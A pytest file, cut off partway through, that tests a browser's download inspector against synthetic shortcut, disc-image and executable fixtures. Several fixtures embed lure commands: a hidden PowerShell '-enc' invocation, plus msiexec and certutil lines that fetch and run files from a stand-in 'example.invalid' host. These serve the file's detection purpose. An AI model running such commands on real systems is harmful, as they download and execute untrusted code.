#!/usr/bin/env python3
r"""Wave 20D tests for Download Safety & Quarantine Inspector.

Verifies:
  1. Pure C++20 `binary_inspector.{h,cc}` compiled and executed directly:
     - Windows ShellLink (.lnk) MS-SHLLINK parser (LinkInfo local/UNC,
       ASCII & UTF-16LE StringData, EnvironmentVariableDataBlock, LOLBins,
       encoded/hidden flags, excessive padding, benign shortcuts, truncation)
     - ISO-9660 (+ Joliet UTF-16BE) disc image inspector (bounded <= 256 root
       entries, embedded .exe/.lnk/.dll + hidden files, benign ISO, truncation)
     - PE32 / PE32+ header & Authenticode Security Directory presence check
       (unsigned vs valid in-bounds table vs tampered table vs disguised .jpg
       & double-extension .pdf.exe, plus bounded seek past 64 KiB on disk)
     - Streaming FIPS 180-4 SHA-256 (NIST vectors + bounded file streaming cap)
  2. Live `download_guard.cc` integration with `binary_inspector` alongside
     `archive_inspector` and `download_hygiene` MotW enforcement on `.lnk`,
     `.iso`, `.img`, `.exe`, `.msi`, `.dll`, `.scr`.
  3. `boring_shelf` Download Safety Inspector (`shelf_data.{h,cc}` &
     `boring_shelf_view.{h,cc}`): off-UI-thread `MayBlock` `ThreadPool` I/O,
     copyable SHA-256, MotW ZoneId=3 status, 1-click Quarantine (Delete),
     OTR safety, WeakPtr/teardown safety, and zero-patch GN `public_deps`
     wiring via `components/boring/newtab/BUILD.gn`.
  4. `fuzz_binary_inspector.cc` standalone (`/W3 /WX`) execution AND
     libFuzzer (`/Zs /W4 /WX -DFUZZING_BUILD_MODE_UNSAFE_FOR_PRODUCTION`).
  5. Strict Chromium 159 `clang-cl /Zs /WX` on `binary_inspector.cc`,
     `download_guard.cc`, `shelf_data.cc`, and `boring_shelf_view.cc`.

Usage:
  TMP=E:/tmp TEMP=E:/tmp python -m pytest boring-core/tools/tests/test_wave20_download_inspector.py
"""

from __future__ import annotations

import hashlib
import json
import os
import re
import shutil
import struct
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

TESTS = Path(__file__).resolve().parent
TOOLS = TESTS.parent
CORE = TOOLS.parent
REPO = CORE.parent
BORING = CORE / "components" / "boring"
DOWNLOADS_DIR = BORING / "downloads"
GUARDS_DIR = BORING / "guards"
NEWTAB_DIR = BORING / "newtab"
SHELF_DIR = (
    CORE
    / "chromium_src"
    / "chrome"
    / "browser"
    / "ui"
    / "views"
    / "side_panel"
    / "boring_shelf"
)
FUZZ_DIR = TOOLS / "fuzz"

BINARY_H = DOWNLOADS_DIR / "binary_inspector.h"
BINARY_CC = DOWNLOADS_DIR / "binary_inspector.cc"
DOWNLOADS_GN = DOWNLOADS_DIR / "BUILD.gn"
NEWTAB_GN = NEWTAB_DIR / "BUILD.gn"
DOWNLOAD_GUARD_CC = GUARDS_DIR / "download_guard.cc"
SHELF_DATA_H = SHELF_DIR / "shelf_data.h"
SHELF_DATA_CC = SHELF_DIR / "shelf_data.cc"
SHELF_VIEW_H = SHELF_DIR / "boring_shelf_view.h"
SHELF_VIEW_CC = SHELF_DIR / "boring_shelf_view.cc"
FUZZ_BINARY_CC = FUZZ_DIR / "fuzz_binary_inspector.cc"

CHROMIUM_159_SRC = Path(r"E:\ung-159-112\build\src")
CHROMIUM_159_OUT = CHROMIUM_159_SRC / "out" / "Default"
CHROMIUM_159_FALLBACK_GEN = Path(r"E:\ung-159-58\build\src\out\Default\gen")
CHROMIUM_159_CLANG_CL = (
    CHROMIUM_159_SRC
    / "third_party"
    / "llvm-build"
    / "Release+Asserts"
    / "bin"
    / "clang-cl.exe"
)

if str(TESTS) not in sys.path:
    sys.path.insert(0, str(TESTS))
if str(TOOLS) not in sys.path:
    sys.path.insert(0, str(TOOLS))

import _probe_cache  # noqa: E402
import check_compile  # noqa: E402


def to_hex(data: str | bytes) -> str:
    raw = data.encode("utf-8") if isinstance(data, str) else data
    return raw.hex() if raw else "-"


def from_hex(text: str) -> str:
    return "" if text == "-" else bytes.fromhex(text).decode("utf-8")


def temp_root() -> str | None:
    return r"E:\tmp" if os.path.isdir(r"E:\tmp") else None


def find_clang_cl() -> Path | None:
    if CHROMIUM_159_CLANG_CL.is_file():
        return CHROMIUM_159_CLANG_CL
    found = shutil.which("clang-cl")
    return Path(found) if found else None


def find_gn() -> Path | None:
    candidates = [
        CHROMIUM_159_OUT / "gn.exe",
        Path(r"E:\ung-159-112\boring-bump\gnbin\gn.exe"),
        Path(r"E:\ung-159-58\build\src\out\Default\gn.exe"),
        Path(r"E:\ung-159-58\boring-bump\gnbin\gn.exe"),
        CHROMIUM_159_SRC / "buildtools" / "win" / "gn.exe",
    ]
    for candidate in candidates:
        if candidate.is_file():
            return candidate
    found = shutil.which("gn")
    return Path(found) if found else None


def materialize_probe(name: str, source: str) -> Path:
    digest = hashlib.sha256(source.encode("utf-8")).hexdigest()[:16]
    probe_dir = _probe_cache.cache_dir() / "probe_src"
    probe_dir.mkdir(parents=True, exist_ok=True)
    probe_path = probe_dir / f"{name}_{digest}.cc"
    if not probe_path.is_file():
        tmp_path = probe_dir / f"{name}_{digest}_{os.getpid()}.tmp"
        tmp_path.write_text(source, encoding="utf-8")
        try:
            tmp_path.replace(probe_path)
        except OSError:
            tmp_path.unlink(missing_ok=True)
            if not probe_path.is_file():
                raise
    return probe_path


LNK_CLSID = bytes(
    [
        0x01,
        0x14,
        0x02,
        0x00,
        0x00,
        0x00,
        0x00,
        0x00,
        0xC0,
        0x00,
        0x00,
        0x00,
        0x00,
        0x00,
        0x00,
        0x46,
    ]
)


def build_synthetic_lnk(
    *,
    local_path: str = "",
    network_share: str = "",
    common_suffix: str = "",
    name: str = "",
    relative_path: str = "",
    working_dir: str = "",
    arguments: str = "",
    icon_location: str = "",
    unicode_strings: bool = True,
    show_command: int = 1,
    env_target: str = "",
) -> bytes:
    """Build a spec-compliant MS-SHLLINK (.lnk) fixture."""
    flags = 0
    if local_path or network_share:
        flags |= 0x00000002  # HasLinkInfo
    if name:
        flags |= 0x00000004
    if relative_path:
        flags |= 0x00000008
    if working_dir:
        flags |= 0x00000010
    if arguments:
        flags |= 0x00000020
    if icon_location:
        flags |= 0x00000040
    if unicode_strings:
        flags |= 0x00000080

    hdr = bytearray(76)
    struct.pack_into("<I", hdr, 0, 0x0000004C)
    hdr[4:20] = LNK_CLSID
    struct.pack_into("<I", hdr, 20, flags)
    struct.pack_into("<I", hdr, 60, show_command)
    out = bytearray(hdr)

    if flags & 0x00000002:
        info_flags = 0
        body = bytearray()
        local_off = 0
        net_off = 0
        suffix_off = 0
        base_hdr_size = 28
        if local_path:
            info_flags |= 0x00000001
            local_off = base_hdr_size + len(body)
            body.extend(local_path.encode("ascii") + b"\x00")
        if network_share:
            info_flags |= 0x00000002
            net_off = base_hdr_size + len(body)
            net_name = network_share.encode("ascii") + b"\x00"
            cnrl_size = 20 + len(net_name)
            body.extend(struct.pack("<IIIII", cnrl_size, 0x00000002, 20, 0, 0))
            body.extend(net_name)
        suffix_off = base_hdr_size + len(body)
        body.extend(common_suffix.encode("ascii") + b"\x00")

        info_size = base_hdr_size + len(body)
        out.extend(
            struct.pack(
                "<IIIIIII",
                info_size,
                base_hdr_size,
                info_flags,
                0,
                local_off,
                net_off,
                suffix_off,
            )
        )
        out.extend(body)

    def append_str(val: str) -> None:
        if unicode_strings:
            raw = val.encode("utf-16le")
            out.extend(struct.pack("<H", len(raw) // 2))
            out.extend(raw)
        else:
            raw = val.encode("ascii")
            out.extend(struct.pack("<H", len(raw)))
            out.extend(raw)

    if name:
        append_str(name)
    if relative_path:
        append_str(relative_path)
    if working_dir:
        append_str(working_dir)
    if arguments:
        append_str(arguments)
    if icon_location:
        append_str(icon_location)

    if env_target:
        blk = bytearray(0x314)
        struct.pack_into("<II", blk, 0, 0x314, 0xA0000001)
        ansi_bytes = env_target.encode("ascii")[:259]
        blk[8 : 8 + len(ansi_bytes)] = ansi_bytes
        uni_bytes = env_target.encode("utf-16le")[:518]
        blk[268 : 268 + len(uni_bytes)] = uni_bytes
        out.extend(blk)

    # TerminalBlock
    out.extend(struct.pack("<I", 0))
    return bytes(out)


def build_synthetic_iso(
    entries: list[tuple[str, int]],
    *,
    joliet_entries: list[tuple[str, int]] | None = None,
) -> bytes:
    """Build a synthetic ISO-9660 (+ optional Joliet SVD) image in memory."""
    block_size = 2048

    def pack_dir_records(items: list[tuple[str, int]], utf16be: bool) -> bytes:
        dir_bytes = bytearray()
        for name, file_flags in items:
            raw_name = name.encode("utf-16be") if utf16be else name.encode("ascii")
            rec_len = 33 + len(raw_name)
            if rec_len % 2 == 1:
                rec_len += 1
            if (len(dir_bytes) % block_size) + rec_len > block_size:
                pad = block_size - (len(dir_bytes) % block_size)
                dir_bytes.extend(b"\x00" * pad)
            rec = bytearray(rec_len)
            rec[0] = rec_len
            rec[25] = file_flags
            rec[32] = len(raw_name)
            rec[33 : 33 + len(raw_name)] = raw_name
            dir_bytes.extend(rec)
        if not dir_bytes or len(dir_bytes) % block_size != 0:
            rem = block_size - (len(dir_bytes) % block_size)
            dir_bytes.extend(b"\x00" * rem)
        return bytes(dir_bytes)

    pvd_dir = pack_dir_records(entries, utf16be=False)
    joliet_dir = (
        pack_dir_records(joliet_entries, utf16be=True)
        if joliet_entries is not None
        else b""
    )

    pvd_lba = 16
    next_desc_lba = 17
    if joliet_entries is not None:
        svd_lba = next_desc_lba
        next_desc_lba += 1
    else:
        svd_lba = -1
    term_lba = next_desc_lba
    root_pvd_lba = term_lba + 1
    root_pvd_sectors = len(pvd_dir) // block_size
    root_joliet_lba = root_pvd_lba + root_pvd_sectors
    root_joliet_sectors = len(joliet_dir) // block_size
    total_sectors = root_joliet_lba + root_joliet_sectors

    iso = bytearray(total_sectors * block_size)

    def write_vd(lba: int, vd_type: int, root_lba: int, root_len: int, joliet: bool):
        off = lba * block_size
        iso[off] = vd_type
        iso[off + 1 : off + 6] = b"CD001"
        iso[off + 6] = 1
        if joliet:
            iso[off + 88 : off + 91] = b"%/E"
        struct.pack_into("<H", iso, off + 128, block_size)
        iso[off + 156] = 34
        struct.pack_into("<I", iso, off + 156 + 2, root_lba)
        struct.pack_into("<I", iso, off + 156 + 10, root_len)

    write_vd(pvd_lba, 1, root_pvd_lba, len(pvd_dir), joliet=False)
    if svd_lba >= 0:
        write_vd(svd_lba, 2, root_joliet_lba, len(joliet_dir), joliet=True)
    term_off = term_lba * block_size
    iso[term_off] = 0xFF
    iso[term_off + 1 : term_off + 6] = b"CD001"
    iso[term_off + 6] = 1

    iso[root_pvd_lba * block_size : (root_pvd_lba + root_pvd_sectors) * block_size] = (
        pvd_dir
    )
    if joliet_dir:
        iso[
            root_joliet_lba * block_size : (root_joliet_lba + root_joliet_sectors)
            * block_size
        ] = joliet_dir
    return bytes(iso)


def build_synthetic_pe(
    *,
    pe64: bool = True,
    with_authenticode: bool = False,
    tamper_security_oob: bool = False,
    pad_before_cert: int = 0,
) -> bytes:
    """Build a synthetic PE32 or PE32+ executable with optional Authenticode table."""
    buf = bytearray(512 + pad_before_cert)
    buf[0:2] = b"MZ"
    pe_off = 0x80
    struct.pack_into("<I", buf, 0x3C, pe_off)
    buf[pe_off : pe_off + 4] = b"PE\x00\x00"
    struct.pack_into("<H", buf, pe_off + 4, 0x8664 if pe64 else 0x014C)
    opt_size = 240 if pe64 else 224
    struct.pack_into("<H", buf, pe_off + 20, opt_size)
    opt_off = pe_off + 24
    struct.pack_into("<H", buf, opt_off, 0x020B if pe64 else 0x010B)
    num_rva_off = opt_off + (108 if pe64 else 92)
    dir_off = opt_off + (112 if pe64 else 96)
    struct.pack_into("<I", buf, num_rva_off, 16)

    if with_authenticode:
        cert_off = len(buf)
        cert_len = 64
        buf.extend(b"\x00" * cert_len)
        struct.pack_into("<II", buf, dir_off + 4 * 8, cert_off, cert_len)
        struct.pack_into("<IHH", buf, cert_off, cert_len, 0x0200, 0x0002)
    elif tamper_security_oob:
        # Claims Authenticode table outside file bounds.
        struct.pack_into("<II", buf, dir_off + 4 * 8, len(buf) + 4096, 128)
    return bytes(buf)


PROBE_SOURCE = r"""
#include <cstdint>
#include <filesystem>
#include <iostream>
#include <sstream>
#include <string>
#include <string_view>
#include <vector>

#include "components/boring/downloads/binary_inspector.h"
#include "components/boring/guards/download_guard.h"

namespace {

std::vector<uint8_t> HexDecodeBytes(std::string_view hex) {
  if (hex == "-") return {};
  auto val = [](char c) -> int {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
  };
  std::vector<uint8_t> out;
  out.reserve(hex.size() / 2);
  for (size_t i = 0; i + 1 < hex.size(); i += 2) {
    int hi = val(hex[i]), lo = val(hex[i + 1]);
    if (hi < 0 || lo < 0) return {};
    out.push_back(static_cast<uint8_t>((hi << 4) | lo));
  }
  return out;
}

std::string HexDecodeStr(std::string_view hex) {
  auto b = HexDecodeBytes(hex);
  return std::string(reinterpret_cast<const char*>(b.data()), b.size());
}

std::string HexEncode(std::string_view text) {
  if (text.empty()) return "-";
  static constexpr char kHex[] = "0123456789abcdef";
  std::string out;
  out.reserve(text.size() * 2);
  for (unsigned char c : text) {
    out.push_back(kHex[(c >> 4) & 0xFu]);
    out.push_back(kHex[c & 0xFu]);
  }
  return out;
}

std::string JsonEscape(std::string_view s) {
  std::string out;
  for (unsigned char c : s) {
    switch (c) {
      case '"': out.append("\\\""); break;
      case '\\': out.append("\\\\"); break;
      case '\n': out.append("\\n"); break;
      case '\r': out.append("\\r"); break;
      case '\t': out.append("\\t"); break;
      default: out.push_back(static_cast<char>(c)); break;
    }
  }
  return out;
}

std::string ReportToJson(const boring::downloads::BinaryInspectionReport& r) {
  std::ostringstream js;
  js << "{\"kind\":\"" << boring::downloads::BinaryFileKindToString(r.kind)
     << "\",\"risk_level\":\""
     << boring::downloads::BinaryRiskLevelToString(r.risk_level)
     << "\",\"summary\":\"" << JsonEscape(r.summary)
     << "\",\"extracted_target\":\"" << JsonEscape(r.extracted_target)
     << "\",\"extracted_args\":\"" << JsonEscape(r.extracted_args)
     << "\",\"has_authenticode_table\":"
     << (r.has_authenticode_table ? "true" : "false")
     << ",\"is_pe64\":" << (r.is_pe64 ? "true" : "false")
     << ",\"extension_mismatch\":"
     << (r.extension_mismatch ? "true" : "false")
     << ",\"sha256_hex\":\"" << JsonEscape(r.sha256_hex)
     << "\",\"findings\":[";
  for (size_t i = 0; i < r.findings.size(); ++i) {
    if (i > 0) js << ",";
    js << "\"" << JsonEscape(r.findings[i]) << "\"";
  }
  js << "]}";
  return js.str();
}

std::filesystem::path Utf8Path(std::string_view utf8) {
  return std::filesystem::path(
      std::u8string_view(reinterpret_cast<const char8_t*>(utf8.data()),
                         utf8.size()));
}

}  // namespace

int main() {
  std::string line;
  while (std::getline(std::cin, line)) {
    if (line.empty()) continue;
    std::istringstream iss(line);
    std::string cmd;
    iss >> cmd;
    if (cmd == "SHA256_STR") {
      std::string hex;
      iss >> hex;
      auto b = HexDecodeBytes(hex);
      std::cout << boring::downloads::ComputeSha256Hex(b) << "\n";
    } else if (cmd == "SHA256_MILLION_A") {
      boring::downloads::Sha256Hasher h;
      std::string chunk(1000, 'a');
      for (int i = 0; i < 1000; ++i) {
        h.Update(chunk);
      }
      std::cout << h.FinalizeHex() << "\n";
    } else if (cmd == "SHA256_FILE") {
      std::string path_hex;
      uint64_t max_bytes = 0;
      iss >> path_hex >> max_bytes;
      std::cout << HexEncode(boring::downloads::ComputeFileSha256Hex(
                       Utf8Path(HexDecodeStr(path_hex)), max_bytes))
                << "\n";
    } else if (cmd == "INSPECT_LNK") {
      std::string hex;
      iss >> hex;
      auto b = HexDecodeBytes(hex);
      auto r = boring::downloads::InspectShellLinkBytes(b);
      std::cout << HexEncode(ReportToJson(r)) << "\n";
    } else if (cmd == "INSPECT_ISO") {
      std::string path_hex;
      iss >> path_hex;
      auto r = boring::downloads::InspectBinaryFile(
          Utf8Path(HexDecodeStr(path_hex)), false);
      std::cout << HexEncode(ReportToJson(r)) << "\n";
    } else if (cmd == "INSPECT_PE") {
      std::string name_hex, data_hex;
      iss >> name_hex >> data_hex;
      auto b = HexDecodeBytes(data_hex);
      auto r = boring::downloads::InspectPeBytes(b, HexDecodeStr(name_hex),
                                                 b.size());
      std::cout << HexEncode(ReportToJson(r)) << "\n";
    } else if (cmd == "INSPECT_FILE") {
      std::string path_hex;
      int want_sha = 0;
      iss >> path_hex >> want_sha;
      auto r = boring::downloads::InspectBinaryFile(
          Utf8Path(HexDecodeStr(path_hex)), want_sha != 0);
      std::cout << HexEncode(ReportToJson(r)) << "\n";
    } else if (cmd == "IS_BIN") {
      std::string name_hex;
      iss >> name_hex;
      std::cout << (boring::downloads::IsInspectableBinaryPath(
                        HexDecodeStr(name_hex))
                        ? "1"
                        : "0")
                << "\n";
    } else if (cmd == "GUARD_INSPECT") {
      std::string path_hex;
      int is_net = 1, apply_motw = 1, inspect_flag = 1, scam = 0;
      iss >> path_hex >> is_net >> apply_motw >> inspect_flag >> scam;
      auto rep = boring::guards::InspectAndSanitizeCompletedDownload(
          Utf8Path(HexDecodeStr(path_hex)), is_net != 0, apply_motw != 0,
          inspect_flag != 0, scam != 0);
      std::ostringstream js;
      js << "{\"sanitized_motw\":" << (rep.sanitized_motw ? "true" : "false")
         << ",\"effective_zone_id\":" << rep.motw_result.effective_zone_id
         << ",\"should_warn\":" << (rep.should_warn ? "true" : "false")
         << ",\"is_dangerous\":" << (rep.is_dangerous ? "true" : "false")
         << ",\"warning_message\":\"" << JsonEscape(rep.warning_message)
         << "\"}";
      std::cout << HexEncode(js.str()) << "\n";
    }
  }
  return 0;
}
"""


class Wave20DownloadInspectorContractTest(unittest.TestCase):
    def test_hygiene_zero_em_dashes_boms_forbidden_words_and_network_calls(
        self,
    ) -> None:
        owned_files = (
            BINARY_H,
            BINARY_CC,
            DOWNLOADS_GN,
            NEWTAB_GN,
            DOWNLOAD_GUARD_CC,
            SHELF_DATA_H,
            SHELF_DATA_CC,
            SHELF_VIEW_H,
            SHELF_VIEW_CC,
            FUZZ_BINARY_CC,
        )
        for path in owned_files:
            self.assertTrue(path.is_file(), f"Missing owned file: {path}")
            raw_bytes = path.read_bytes()
            self.assertGreater(len(raw_bytes), 0, f"Zero-byte file: {path}")
            self.assertFalse(
                raw_bytes.startswith(b"\xef\xbb\xbf"), f"UTF-8 BOM in {path}"
            )
            text = raw_bytes.decode("utf-8")
            self.assertNotIn("\u2014", text, f"Em dash in {path.name}")
            self.assertNotIn("&mdash;", text.lower(), f"&mdash; in {path.name}")
            self.assertNotIn("&#8212;", text, f"&#8212; in {path.name}")
            self.assertNotIn("&#x2014;", text.lower(), f"&#x2014; in {path.name}")
            self.assertNotRegex(
                text, r"(?i)\bsenior\b", f"Forbidden word in {path.name}"
            )
        self_bytes = Path(__file__).read_bytes()
        self.assertFalse(self_bytes.startswith(b"\xef\xbb\xbf"))
        self.assertNotIn("\u2014", self_bytes.decode("utf-8"))

        # Pure binary_inspector must have zero Chromium/content/network deps.
        url_re = re.compile(r"['\"]https?://[A-Za-z0-9.-]+")
        forbidden_tokens = (
            '#include "base/',
            '#include "chrome/',
            '#include "content/',
            '#include "net/',
            '#include "services/network/',
            "URLLoader",
            "SimpleURLLoader",
            "winhttp",
            "wininet",
            "winsock",
        )
        for path in (BINARY_H, BINARY_CC):
            code = "\n".join(
                ln
                for ln in path.read_text(encoding="utf-8").splitlines()
                if not ln.lstrip().startswith(("//", "/*", "*"))
            )
            for tok in forbidden_tokens:
                self.assertNotIn(tok, code, f"{tok!r} in {path.name}")
            self.assertEqual(
                url_re.findall(code), [], f"Hardcoded remote URL in {path.name}"
            )

    def test_gn_targets_and_gn_format_clean(self) -> None:
        dl_gn = DOWNLOADS_GN.read_text(encoding="utf-8")
        self.assertIn('"binary_inspector.cc"', dl_gn)
        self.assertIn('"binary_inspector.h"', dl_gn)
        core_block = dl_gn.split('source_set("downloads_core")', 1)[1].split(
            'source_set("downloads")', 1
        )[0]
        for forbidden in ("//chrome/", "//content/", "//base", "//net"):
            self.assertNotIn(forbidden, core_block)

        nt_gn = NEWTAB_GN.read_text(encoding="utf-8")
        self.assertIn('"//components/boring/downloads"', nt_gn)
        self.assertIn("public_deps", nt_gn)

        gn_bin = find_gn()
        if not gn_bin:
            self.skipTest("gn.exe not found")
        for gn_file in (DOWNLOADS_GN, NEWTAB_GN):
            done = subprocess.run(
                [str(gn_bin), "format", "--dry-run", str(gn_file)],
                capture_output=True,
                text=True,
                timeout=30,
            )
            self.assertEqual(
                done.returncode,
                0,
                f"gn format --dry-run failed on {gn_file}:\n{done.stdout}\n{done.stderr}",
            )

    def test_download_guard_and_boring_shelf_wiring_contracts(self) -> None:
        guard_cc = DOWNLOAD_GUARD_CC.read_text(encoding="utf-8")
        self.assertIn(
            '#include "components/boring/downloads/binary_inspector.h"', guard_cc
        )
        self.assertIn("downloads::IsInspectableBinaryPath(", guard_cc)
        self.assertIn("downloads::InspectBinaryFile(", guard_cc)
        self.assertIn("base::ThreadPool::PostTaskAndReplyWithResult(", guard_cc)
        self.assertIn("base::MayBlock()", guard_cc)

        shelf_data_cc = SHELF_DATA_CC.read_text(encoding="utf-8")
        self.assertIn("boring::downloads::ComputeFileSha256Hex(", shelf_data_cc)
        self.assertIn(
            "boring::downloads::BuildZoneIdentifierStreamPath(", shelf_data_cc
        )
        self.assertIn("boring::downloads::SanitizeZoneIdentifier(", shelf_data_cc)
        self.assertIn("boring::downloads::InspectZipFile(", shelf_data_cc)
        self.assertIn("boring::downloads::InspectBinaryFile(", shelf_data_cc)
        self.assertIn("ZoneId=3", shelf_data_cc)
        self.assertIn("DeleteDownloadFileOffThread(", shelf_data_cc)
        self.assertNotIn("CreateSolidSidedBorder(", shelf_data_cc)

        shelf_view_cc = SHELF_VIEW_CC.read_text(encoding="utf-8")
        self.assertIn("base::ThreadPool::PostTaskAndReplyWithResult(", shelf_view_cc)
        self.assertIn("base::MayBlock()", shelf_view_cc)
        self.assertIn("InspectDownloadFileOffThread", shelf_view_cc)
        self.assertIn("DeleteDownloadFileOffThread", shelf_view_cc)
        self.assertIn("ui::ScopedClipboardWriter", shelf_view_cc)
        self.assertIn("MarkAsOffTheRecord()", shelf_view_cc)
        self.assertIn("Copy SHA-256", shelf_view_cc)
        self.assertIn("Quarantine", shelf_view_cc)
        self.assertIn("item->DeleteFile(", shelf_view_cc)
        self.assertIn("item->Remove()", shelf_view_cc)
        self.assertIn("weak_factory_.InvalidateWeakPtrs()", shelf_view_cc)
        self.assertIn("IsRegular()", shelf_view_cc)
        self.assertNotIn("CreateSolidSidedBorder(", shelf_view_cc)

        # No "chrome" / "chromium" in visible u"..." UI strings.
        for path in (SHELF_DATA_H, SHELF_DATA_CC, SHELF_VIEW_H, SHELF_VIEW_CC):
            text = path.read_text(encoding="utf-8")
            for literal in re.findall(r'u"([^"]*)"', text):
                self.assertNotRegex(
                    literal, r"(?i)chrom(e|ium)", f"{path.name}: {literal}"
                )


class Wave20BinaryInspectorRuntimeTest(unittest.TestCase):
    exe: str | None = None

    @classmethod
    def setUpClass(cls) -> None:
        probe_cc = materialize_probe("w20d_binary_inspector_probe", PROBE_SOURCE)
        cls.exe = _probe_cache.build_probe(
            "w20d_binary_inspector_probe",
            [
                probe_cc,
                BINARY_CC,
                DOWNLOAD_GUARD_CC,
                DOWNLOADS_DIR / "archive_inspector.cc",
                DOWNLOADS_DIR / "download_hygiene.cc",
            ],
            include_dirs=[CORE],
            extra_flags=(
                "/DBORING_DOWNLOAD_GUARD_STANDALONE",
                "/DBORING_DOWNLOAD_GUARD_WITH_BINARY_INSPECTOR",
            ),
        )

    def run_cmds(self, *cmds: str) -> list[str]:
        assert self.exe is not None
        done = subprocess.run(
            [self.exe],
            input="\n".join(cmds) + "\n",
            capture_output=True,
            text=True,
            timeout=120,
        )
        self.assertEqual(done.returncode, 0, done.stderr)
        lines = done.stdout.splitlines()
        self.assertEqual(len(lines), len(cmds), lines)
        return lines

    def test_sha256_fips_180_4_vectors_and_bounded_streaming_file_hash(self) -> None:
        with tempfile.TemporaryDirectory(prefix="w20d_sha_", dir=temp_root()) as td:
            big_file = Path(td) / "sample_200k.bin"
            payload = (b"BoringBrowserWave20D" * 10240) + b"tail"
            big_file.write_bytes(payload)
            expected_file_sha = hashlib.sha256(payload).hexdigest()

            lines = self.run_cmds(
                f"SHA256_STR {to_hex(b'')}",
                f"SHA256_STR {to_hex(b'abc')}",
                f"SHA256_STR {to_hex(b'abcdbcdecdefdefgefghfghighijhijkijkljklmklmnlmnomnopnopq')}",
                "SHA256_MILLION_A",
                f"SHA256_FILE {to_hex(str(big_file))} {10 * 1024 * 1024}",
                f"SHA256_FILE {to_hex(str(big_file))} 1024",
            )
            self.assertEqual(
                lines[0],
                "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            )
            self.assertEqual(
                lines[1],
                "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad",
            )
            self.assertEqual(
                lines[2],
                "248d6a61d20638b8e5c026930c3e6039a33ce45964ff2167f6ecedd419db06c1",
            )
            self.assertEqual(
                lines[3],
                "cdc76e5c9914fb9281a1c7e284d73e67f1809a48a497200e046d39ccc7112cd0",
            )
            self.assertEqual(from_hex(lines[4]), expected_file_sha)
            # File exceeds explicit 1024-byte cap -> safely returns empty string.
            self.assertEqual(from_hex(lines[5]), "")

    def test_lnk_shell_link_lures_and_benign_shortcut(self) -> None:
        ps_lure = build_synthetic_lnk(
            local_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            arguments="-NoP -WindowStyle Hidden -enc SQBFAFgA",
            unicode_strings=True,
            show_command=7,
        )
        msi_remote = build_synthetic_lnk(
            local_path=r"C:\Windows\System32\msiexec.exe",
            arguments="/i https://cdn.example.invalid/update.msi /qn",
            unicode_strings=False,
            show_command=1,
        )
        unc_lure = build_synthetic_lnk(
            network_share=r"\\192.0.2.15\webdav",
            common_suffix="invoice_payload.exe",
            unicode_strings=True,
            show_command=1,
        )
        env_padded = build_synthetic_lnk(
            env_target=r"%COMSPEC%",
            arguments=(" " * 80)
            + "/c certutil -urlcache -f https://cdn.example.invalid/a.exe",
            unicode_strings=True,
            show_command=0,
        )
        benign = build_synthetic_lnk(
            local_path=r"C:\Program Files\MyNotesApp\notes.exe",
            working_dir=r"C:\Program Files\MyNotesApp",
            unicode_strings=True,
            show_command=1,
        )
        truncated = ps_lure[:90]

        lines = self.run_cmds(
            f"INSPECT_LNK {to_hex(ps_lure)}",
            f"INSPECT_LNK {to_hex(msi_remote)}",
            f"INSPECT_LNK {to_hex(unc_lure)}",
            f"INSPECT_LNK {to_hex(env_padded)}",
            f"INSPECT_LNK {to_hex(benign)}",
            f"INSPECT_LNK {to_hex(truncated)}",
        )
        reports = [json.loads(from_hex(ln)) for ln in lines]

        # 1. PowerShell -enc + hidden window lure
        self.assertEqual(reports[0]["kind"], "shell_link")
        self.assertEqual(reports[0]["risk_level"], "dangerous")
        self.assertIn("powershell.exe", reports[0]["extracted_target"].lower())
        self.assertIn("-enc", reports[0]["extracted_args"].lower())
        self.assertTrue(any("powershell" in f.lower() for f in reports[0]["findings"]))

        # 2. ASCII msiexec with remote URL
        self.assertEqual(reports[1]["risk_level"], "dangerous")
        self.assertTrue(any("msiexec" in f.lower() for f in reports[1]["findings"]))
        self.assertTrue(
            any("remote network url" in f.lower() for f in reports[1]["findings"])
        )

        # 3. UNC network share target
        self.assertEqual(reports[2]["risk_level"], "dangerous")
        self.assertIn(r"\\192.0.2.15\webdav", reports[2]["extracted_target"])
        self.assertTrue(any("unc" in f.lower() for f in reports[2]["findings"]))

        # 4. EnvironmentVariableDataBlock %COMSPEC% + blank padding + hidden show
        self.assertEqual(reports[3]["risk_level"], "dangerous")
        self.assertTrue(any("padding" in f.lower() for f in reports[3]["findings"]))

        # 5. Benign local app shortcut -> safe, exact target extracted
        self.assertEqual(reports[4]["kind"], "shell_link")
        self.assertEqual(reports[4]["risk_level"], "safe")
        self.assertEqual(
            reports[4]["extracted_target"], r"C:\Program Files\MyNotesApp\notes.exe"
        )
        self.assertEqual(reports[4]["extracted_args"], "")

        # 6. Truncated .lnk -> caution, zero crash
        self.assertEqual(reports[5]["risk_level"], "caution")

    def test_iso9660_and_joliet_static_inspection(self) -> None:
        with tempfile.TemporaryDirectory(prefix="w20d_iso_", dir=temp_root()) as td:
            root = Path(td)
            evil_iso = root / "invoice_disc.iso"
            evil_iso.write_bytes(
                build_synthetic_iso(
                    [
                        ("README.TXT;1", 0x00),
                        ("INVOICE.LNK;1", 0x00),
                        ("LOADER.DLL;1", 0x01),  # hidden attribute
                    ]
                )
            )
            joliet_iso = root / "joliet_setup.iso"
            joliet_iso.write_bytes(
                build_synthetic_iso(
                    [("README.TXT;1", 0x00)],
                    joliet_entries=[("SetupInstaller.exe;1", 0x00)],
                )
            )
            clean_iso = root / "manual_docs.iso"
            clean_iso.write_bytes(
                build_synthetic_iso(
                    [
                        ("README.TXT;1", 0x00),
                        ("HANDBOOK.PDF;1", 0x00),
                    ]
                )
            )
            many_entries_iso = root / "many_files.iso"
            many_entries_iso.write_bytes(
                build_synthetic_iso([(f"DOC{i:03d}.TXT;1", 0x00) for i in range(280)])
            )

            lines = self.run_cmds(
                f"INSPECT_ISO {to_hex(str(evil_iso))}",
                f"INSPECT_ISO {to_hex(str(joliet_iso))}",
                f"INSPECT_ISO {to_hex(str(clean_iso))}",
                f"INSPECT_ISO {to_hex(str(many_entries_iso))}",
            )
            reps = [json.loads(from_hex(ln)) for ln in lines]

            self.assertEqual(reps[0]["kind"], "iso9660")
            self.assertEqual(reps[0]["risk_level"], "dangerous")
